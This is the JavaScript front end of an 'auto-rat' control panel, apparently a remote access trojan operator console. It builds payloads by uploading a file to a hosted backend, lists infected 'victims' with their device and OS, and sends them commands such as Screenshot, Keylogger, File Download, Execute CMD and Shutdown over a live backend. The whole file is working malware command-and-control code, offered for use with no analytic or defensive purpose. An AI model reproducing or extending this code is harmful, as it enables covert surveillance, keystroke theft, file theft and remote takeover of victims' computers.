// app.js

// Configuration
const BACKEND_URL = 'https://auto-rat-backend.onrender.com'; // REPLACE WITH YOUR RENDER URL
const SOCKET_URL = BACKEND_URL.replace('http', 'ws'); // Convert http -> ws

// State
let currentVictimId = null;
let socket = null;

// --- Navigation Logic ---
function showPage(pageName) {
    // Hide all pages
    document.querySelectorAll('.page-section').forEach(el => el.classList.add('hidden'));
    document.querySelectorAll('.nav-btn').forEach(el => el.classList.remove('active-nav'));
    
    // Show selected page
    document.getElementById(`page-${pageName}`).classList.remove('hidden');
    document.getElementById(`nav-${pageName}`).classList.add('active-nav');

    // Specific page actions
    if (pageName === 'dashboard') {
        fetchVictims();
    } else if (pageName === 'control' && currentVictimId) {
        loadControlPanel(currentVictimId);
    }
}

// --- Socket Connection ---
function initSocket() {
    socket = io(SOCKET_URL, {
        transports: ['websocket'],
        reconnection: true
    });

    socket.on('connect', () => {
        console.log('Connected to backend');
        // If we are on dashboard, refresh list
        if (!document.getElementById('page-dashboard').classList.contains('hidden')) {
            fetchVictims();
        }
    });

    socket.on('disconnect', () => {
        console.log('Disconnected from backend');
    });
}

// Initialize Socket on Load
document.addEventListener('DOMContentLoaded', () => {
    initSocket();
    showPage('generator'); // Default view
});

// --- Generator Logic ---
const generateBtn = document.getElementById('generateBtn');
const fileInput = document.getElementById('fileInput');
const progressBar = document.getElementById('progressBar');
const progressText = document.getElementById('progressText');
const errorMsg = document.getElementById('errorMsg');

generateBtn.addEventListener('click', async () => {
    const file = fileInput.files[0];
    if (!file) {
        showError("Please select a file first.");
        return;
    }

    // Reset UI
    errorMsg.classList.add('hidden');
    let progress = 0;
    const interval = setInterval(() => {
        progress += 10;
        if (progress > 90) progress = 90;
        progressBar.style.width = `${progress}%`;
        progressText.innerText = `${progress}%`;
    }, 500);

    try {
        const formData = new FormData();
        formData.append('file', file);

        const response = await fetch(`${BACKEND_URL}/upload`, {
            method: 'POST',
            body: formData
        });

        clearInterval(interval);
        progressBar.style.width = '100%';
        progressText.innerText = '100%';

        if (!response.ok) throw new Error(`Server error: ${response.status}`);

        const data = await response.json();
        alert('Payload generated successfully!');
        
        // Trigger download
        window.location.href = `${BACKEND_URL}${data.downloadUrl}`;

    } catch (error) {
        clearInterval(interval);
        showError(`Failed: ${error.message}. Check console.`);
        console.error(error);
    }
});

function showError(msg) {
    errorMsg.innerText = msg;
    errorMsg.classList.remove('hidden');
}

// --- Dashboard Logic ---
async function fetchVictims() {
    const grid = document.getElementById('victimGrid');
    grid.innerHTML = '<div class="col-span-full text-center text-gray-500 py-10">Loading victims...</div>';

    try {
        const response = await fetch(`${BACKEND_URL}/victims`);
        if (!response.ok) throw new Error('Failed to fetch victims');
        
        const victims = await response.json();
        
        if (victims.length === 0) {
            grid.innerHTML = '<div class="col-span-full text-center text-gray-500 py-10">No active victims.</div>';
            return;
        }

        grid.innerHTML = '';
        victims.forEach(victim => {
            const card = document.createElement('div');
            card.className = 'bg-gray-800 p-4 rounded-lg shadow cursor-pointer hover:bg-gray-750 transition';
            card.onclick = () => {
                currentVictimId = victim._id;
                showPage('control');
            };
            
            card.innerHTML = `
                <div class="flex justify-between items-center mb-2">
                    <h3 class="font-bold text-lg">${victim.name || 'Unknown Device'}</h3>
                    <div class="w-3 h-3 rounded-full ${victim.status === 'Active' ? 'bg-green-500' : 'bg-gray-500'}"></div>
                </div>
                <p class="text-sm text-gray-400">${victim.os || 'Unknown OS'}</p>
                <p class="text-xs text-gray-500 mt-2">Last seen: ${new Date(victim.lastSeen).toLocaleTimeString()}</p>
            `;
            grid.appendChild(card);
        });

    } catch (error) {
        grid.innerHTML = `<div class="col-span-full text-center text-red-400">Error: ${error.message}</div>`;
    }
}

// --- Control Panel Logic ---
const commands = [
    { name: 'Screenshot', icon: '📷' },
    { name: 'Keylogger', icon: '⌨️' },
    { name: 'File Download', icon: '💾' },
    { name: 'Execute CMD', icon: '💻' },
    { name: 'Shutdown', icon: '⭘' }
];

function loadControlPanel(victimId) {
    const btnContainer = document.getElementById('commandButtons');
    btnContainer.innerHTML = '';

    commands.forEach(cmd => {
        const btn = document.createElement('button');
        btn.className = 'flex items-center gap-2 px-3 py-2 bg-blue-600 hover:bg-blue-700 rounded text-sm';
        btn.innerHTML = `<span>${cmd.icon}</span> ${cmd.name}`;
        btn.onclick = () => sendCommand(victimId, cmd.name);
        btnContainer.appendChild(btn);
    });

    // Simulate screen update (since we don't have a real streaming endpoint yet)
    const screenLoader = document.getElementById('screenLoader');
    const screenImg = document.getElementById('screenImage');
    
    // Clear previous image
    screenImg.src = '';
    screenImg.classList.add('hidden');
    screenLoader.classList.remove('hidden');

    // Mock loading screen after 2 seconds
    setTimeout(() => {
        // In a real app, you'd fetch an actual screenshot URL here
        screenLoader.classList.add('hidden');
        screenImg.classList.remove('hidden');
        // Using a placeholder image for demo purposes
        screenImg.src = 'https://placehold.co/600x400/1f2937/FFF?text=Live+Screen+Stream'; 
    }, 2000);
}

async function sendCommand(victimId, command) {
    try {
        const response = await fetch(`${BACKEND_URL}/commands/${victimId}`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ command })
        });
        
        if (!response.ok) throw new Error('Command failed');
        
        // Visual feedback
        alert(`Command "${command}" sent to ${victimId.substring(0,5)}...`);
        
    } catch (error) {
        console.error('Send command error:', error);
        alert('Failed to send command. Is the victim online?');
    }
}
